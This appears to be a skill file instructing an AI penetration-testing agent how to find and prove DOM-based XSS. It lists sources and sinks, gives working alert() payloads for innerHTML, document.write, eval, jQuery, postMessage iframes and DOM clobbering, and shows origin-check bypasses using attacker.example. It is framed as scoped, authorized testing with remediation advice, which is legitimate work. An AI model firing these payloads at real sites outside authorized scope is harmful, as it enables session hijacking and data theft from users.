---
id: dom-xss
name: DOM XSS
description: "DOM-based cross-site scripting with source→sink tracing, sink-specific payloads, postMessage origin bypass, DOM clobbering, window.name abuse, jQuery selector injection and browser execution proof."
aliases: [dom-xss, dom-based-xss, dxss]
triggers: [dom xss, dom based xss, dom, source sink, postmessage, innerhtml, document write, dom clobbering]
route: xss
---

# DOM XSS

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Scope is DOM-based only. Server reflection → reflected-xss. Persistence → stored-xss. -->
<!-- Tool watchdog applies: any crawler / DOM scanner / JS analyzer > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop at first proof: execution in a real browser with the source→sink flow traced. -->
<!-- No destructive payloads: no real cookie exfil against real users, no RCE chains. -->

## When to use

Client-side JavaScript reads an attacker-controlled **source** and writes it to a
dangerous **sink**, without proper sanitization. The malicious payload never
appears in the server response.

Also use when:

- URL fragment (`#`) drives DOM manipulation.
- `postMessage` listener exists without origin check.
- `innerHTML` / `document.write` / `eval` is reachable from URL, storage, or
  `window.name`.
- A jQuery app uses `$(location.hash)` or `.html()`.
- A DOMPurify/sanitizer is present (check version + partial coverage).

Out of scope (load the listed skill):

- Server reflection → `reflected-xss`
- Stored/persistent → `stored-xss`
- Deep CSP bypass matrix → record a coverage gap (no dedicated CSP-bypass skill
  is registered)
- Post-exploitation RCE → use the matching class skill

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- A browser you control (Chrome DevTools MCP or manual) — `curl` cannot test DOM
  XSS.
- Access to the target's JS (view source, DevTools Sources, Network tab).
- Baseline page state (raw, timestamped).
- Stop condition written: first proof of execution with source→sink traced, then
  stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout,
   `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected
   cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason,
   evidence path.

Applies to `domdig`, `domloggerpp`, custom DOM scanners, JS-deobfuscation
batches.

## Phase 0 — Identify the source

Sources are inputs an attacker can control.

### URL-based

```js
document.URL
document.documentURI
document.baseURI
location // .href, .hash, .search, .pathname
document.referrer
```

### Storage-based

```js
document.cookie
window.name // persists across cross-origin navigations!
localStorage
sessionStorage
```

### Message-based

```js
window.addEventListener('message', function(e) { /* uses e.data unsafely */ })
```

### Discovery

- [ ] DevTools → Sources → Search (Ctrl+Shift+F) for:
  - `location.hash`, `location.search`, `location.href`, `document.URL`
  - `document.referrer`, `window.name`
  - `postMessage`, `addEventListener.*message`
  - `localStorage.getItem`, `sessionStorage.getItem`, `document.cookie`
- [ ] Network tab: list all loaded JS (including dynamically loaded scripts).
- [ ] DOM Invader (Burp) auto-traces sources → sinks.
- [ ] `domloggerpp` extension logs DOM property access.

## Phase 1 — Identify the sink

### HTML injection sinks

```js
element.innerHTML = ...
element.outerHTML = ...
element.insertAdjacentHTML(...)
document.write(...)
document.writeln(...)
```

`innerHTML` blocks `<script>` in modern browsers — use `<img onerror>` etc.

### JS execution sinks

```js
eval(...)
Function(...)()
setTimeout(string, ...)
setInterval(string, ...)
setImmediate(string, ...)
```

### URL / navigation sinks

```js
location = ...
location.href = ...
location.assign(...)
location.replace(...)
window.open(...)
```

### jQuery sinks

```js
$(...)              // selector injection
$.html(...)
$.append(...)
$.prepend(...)
$.after(...)
$.before(...)
$.parseHTML(...)
$.globalEval(...)
```

## Phase 2 — Trace source → sink

Follow the data through the JS. Record every intermediate variable and every
sanitization call.

### Example 1 — hash → innerHTML

```js
var content = location.hash.substring(1);
document.getElementById('output').innerHTML = content;
```

Exploit (payload in fragment — never sent to server):

```text
https://target/page#<img src=x onerror=alert(document.domain)>
```

### Example 2 — query → document.write

```js
var search = new URLSearchParams(location.search);
document.write('<h1>Results for: ' + search.get('q') + '</h1>');
```

Exploit:

```text
https://target/page?q=</h1><script>alert(document.domain)</script>
```

### Example 3 — query → eval

```js
var config = location.search.substring(1);
eval('var settings = {' + config + '}');
```

Exploit:

```text
https://target/page?};alert(document.domain);//
```

### Example 4 — postMessage → innerHTML

```js
window.addEventListener('message', function(e) {
  document.getElementById('widget').innerHTML = e.data;
});
```

Exploit (attacker page):

```html
<iframe src="https://target/page" onload="
  this.contentWindow.postMessage('<img src=x onerror=alert(document.domain)>','*')
"></iframe>
```

### Example 5 — window.name

```js
document.getElementById('greeting').innerHTML = name; // resolves to window.name
```

Exploit (`window.name` persists across navigations):

```html
<iframe name="<img src=x onerror=alert(document.domain)>" src="https://target/page"></iframe>
```

### Example 6 — jQuery selector injection

```js
$(location.hash);
```

Exploit:

```text
https://target/page#<img src=x onerror=alert(1)>
```

## Phase 3 — Sink-specific payloads

### innerHTML / outerHTML (`<script>` blocked)

```text
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
<details open ontoggle=alert(document.domain)>
<iframe srcdoc="<script>alert(document.domain)</script>">
```

### document.write / document.writeln

```text
</h1><script>alert(document.domain)</script>
<script>alert(document.domain)</script>
```

### eval / Function / setTimeout(string)

```text
);alert(document.domain);//
'-alert(document.domain)-'
1;alert(document.domain)
```

### location / location.href / assign

```text
javascript:alert(document.domain)
javascript://%0aalert(document.domain)
```

### jQuery $() selector

```text
<img src=x onerror=alert(1)>
```

### postMessage

Attacker page:

```html
<iframe src="https://target/page" onload="
  this.contentWindow.postMessage('<img src=x onerror=alert(document.domain)>','*')
"></iframe>
```

## Phase 4 — postMessage origin bypass

### No origin check

- [ ] Listener uses `e.data` with no `e.origin` check → exploitable from any
      origin.

### Weak origin check

```js
if (e.origin !== 'https://trusted.com') return;
```

- [ ] Strict `===` → check whether any trusted origin has XSS or open redirect to
      chain.
- [ ] `indexOf('trusted.com')` or `startsWith` → bypass with
      `https://trusted.com.attacker.example`.
- [ ] `endsWith('trusted.com')` → bypass with
      `https://attacker.example/trusted.com`.
- [ ] Regex without anchors → check for `.` matching anything.

### Wildcard target origin

- [ ] `postMessage(msg, '*')` on the trusted side leaks to any opener.
- [ ] Chain with a malicious opener to capture the message.

## Phase 5 — DOM clobbering

When the page references DOM elements by id/name without proper checks.

```html
<!-- If code does: if (window.config) { url = config.url } -->
<a id=config><a id=config name=url href="javascript:alert(1)">

<!-- If code does: element.innerHTML = defaultText -->
<img name=defaultText src=x onerror=alert(1)>
```

- [ ] Confirm the property is read by code you can influence.
- [ ] Verify the clobbered value reaches a sink.

## Phase 6 — Sanitizer / Trusted Types notes

### DOMPurify present

- [ ] Check version (older versions have known bypasses).
- [ ] Try mXSS: `<noscript><p title="</noscript><img src=x onerror=alert(1)>">`
- [ ] Check whether sanitization applies to all sources or only some (partial
      gap).
- [ ] Check for DOM clobbering to bypass configuration.

### Trusted Types

- [ ] If `require-trusted-types-for 'script'` is set, `innerHTML =` requires a
      `TrustedHTML`.
- [ ] Look for policy passthrough, non-TT sinks, or a default policy with lax
      rules.
- [ ] Only pivot to deep TT bypass if the policy is clearly misconfigured; else
      note and stop.

## Phase 7 — Browser execution proof

- [ ] Open the exact URL in a real browser (Chrome DevTools MCP or manual).
- [ ] Confirm execution: console log, DOM change, alert, network callback.
- [ ] Trace in DevTools: breakpoint at the sink, inspect source → sink.
- [ ] Screenshot the browser (address bar + console + DOM).
- [ ] Repeat twice from a clean session.

### Tools (bounded)

```text
# DOM Invader — Burp Suite browser (Proxy → Open Browser → DOM Invader tab)
# domdig — headless Chrome DOM XSS scanner
domdig https://target/page
# domloggerpp — browser extension logging DOM access
# https://github.com/kevin-mizu/domloggerpp
```

- [ ] Watchdog applies.
- [ ] Verify every automated hit manually before claiming.

## Phase 8 — Impact demonstration (safe)

Demonstrate impact on your own test account.

- [ ] Console log with `document.domain` (evidence of execution context).
- [ ] On your own account: read a non-sensitive DOM field (e.g., your own display
      name).
- [ ] Do not steal real cookies, do not run a keylogger, do not modify other
      users' data.
- [ ] For `window.name` + admin flows, exfiltrate only your own test-account
      secrets.

## Phase 9 — CSP on the sink route

Only check CSP on the exact route that hosts the sink.

- [ ] `Content-Security-Policy` header present?
- [ ] `script-src` allows your payload's origin / `'unsafe-inline'` /
      `'unsafe-eval'`?
- [ ] `default-src` applies?
- [ ] `base-uri` restricted?

If CSP blocks the payload:

- [ ] Note the block, do not pivot to full CSP-bypass matrix here.
- [ ] Record a coverage gap; no dedicated CSP-bypass skill is registered (JSONP,
      AngularJS CDN, base-uri, unsafe-eval).
- [ ] A DOM XSS blocked by CSP is still a finding, but severity is lower.

## Phase 10 — Routing

- [ ] Payload also appears in the HTTP response? → also `reflected-xss`.
- [ ] Payload persists for other users? → also `stored-xss`.
- [ ] `postMessage` with no origin check from a trusted origin? → chain with open
      redirect / XSS.
- [ ] DOM XSS on a login page? → credential theft via phishing overlay (cross-ref
      `csrf`/`clickjacking`).

## High-value signals

- URL or hash reaches a sink with no user interaction.
- `postMessage` handler accepts any origin or uses wildcard target origin.
- Token or DOM data exfiltratable from the execution context.
- Sanitizer version known-vulnerable (DOMPurify bypass).
- Trusted Types policy passthrough or non-TT sink.
- `window.name` persists across navigations into a sink.
- jQuery selector injection from `location.hash`.

## Evidence

- Source, sink, and the tainted data flow (JS lines + variables).
- Browser + UTC timestamp, DOM snapshot and console proof.
- Minimal payload that demonstrates execution without harming users.
- Response headers (CSP) on the sink-hosting route.
- For `postMessage`: attacker page + iframe + message payload.
- For DOM clobbering: the injected elements + the sink that consumed them.
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- Value sanitized or encoded before the sink.
- Sink unreachable from the attacker-controlled source.
- CSP or Trusted Types blocks execution and no bypass exists (record lower
  severity).
- Requires the victim to paste/type the payload (self-XSS).
- Server-side reflection only; no DOM path.
- `innerHTML` reached but `<script>` inert and no event handler variant works.
- `postMessage` origin check is strict and no trusted origin is exploitable.
- `window.name` clobbered but the JS reads a different variable.
- jQuery `$()` selector injection blocked by a sanitizer you verified is
  effective.

## Learning engine hooks (optional, recommended)

`during_testing` signals: `dom_source_hash`, `dom_source_query`,
`dom_source_postmessage`, `dom_source_window_name`, `dom_sink_innerhtml`,
`dom_sink_eval`, `dom_sink_jquery`, `postmessage_no_origin`,
`postmessage_weak_origin`, `dom_clobbering`, `sanitizer_bypass`,
`trusted_types_gap`, `csp_blocks_dom_payload`, `browser_execution_confirmed`.

`after_finding` severity calibrated by `prioritization.md`; non-confirmed capped
at P2.

## Promotion & FP gate

- Never promote past OBSERVATION without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` §17.3 before any report.
- Stop at the first proof of execution with the source→sink traced.
- No destructive payloads: no real cookie exfil, no keylogger on real users, no
  RCE chains.
- `curl` is insufficient — execution proof requires a real browser.
- Verify every automated hit manually before claiming.

## Reporting

Name the source, the sink, and the execution context. Include the exact URL, the
JS lines/variables in the trace, browser + console + DOM evidence, and the
response headers (CSP). For `postMessage`, include the attacker page and message
payload. Recommend safe DOM APIs (`textContent`, `setAttribute`),
context-aware sanitization, Trusted Types, and a strict CSP.
